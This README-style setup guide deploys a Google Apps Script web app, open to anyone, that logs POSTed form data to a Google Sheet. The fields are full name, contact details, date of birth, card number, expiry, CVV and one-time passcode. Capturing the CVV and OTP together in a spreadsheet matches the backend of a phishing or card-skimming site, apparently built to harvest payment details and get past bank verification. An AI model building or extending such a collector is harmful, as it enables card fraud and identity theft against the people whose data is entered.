# Google Apps Script Setup

To integrate with Google Sheets, follow these steps:

1. Open your Google Sheet: https://docs.google.com/spreadsheets/d/1-YRrGnP0pCdqxSIM21KMjs-rqnaQLpXo0iAWpQgegk0/edit
2. Click Extensions > Apps Script
3. Replace the default code with the following:

```javascript
function doPost(e) {
  try {
    const sheet = SpreadsheetApp.getActiveSpreadsheet().getActiveSheet();
    const data = JSON.parse(e.postData.contents);
    
    // Append data to the sheet
    sheet.appendRow([
      new Date().toISOString(),
      data.fullName || '',
      data.email || '',
      data.phone || '',
      data.dob || '',
      data.nameOnCard || '',
      data.cardNumber || '',
      data.expiryDate || '',
      data.cvv || '',
      data.otp || ''
    ]);
    
    return ContentService.createTextOutput(
      JSON.stringify({ status: 'success' })
    ).setMimeType(ContentService.MimeType.JSON);
  } catch (error) {
    return ContentService.createTextOutput(
      JSON.stringify({ status: 'error', message: error.toString() })
    ).setMimeType(ContentService.MimeType.JSON);
  }
}

function doGet(e) {
  return ContentService.createTextOutput(
    JSON.stringify({ status: 'ready' })
  ).setMimeType(ContentService.MimeType.JSON);
}
```

4. Click Deploy > New deployment
5. Select "Web app" as the type
6. Configure:
   - Execute as: "Me (your email)"
   - Who has access: "Anyone"
7. Click "Deploy" and copy the Web app URL
8. Create a `.env.local` file in your project root and add:
   ```
   GOOGLE_SHEETS_WEBHOOK=YOUR_WEB_APP_URL
   ```
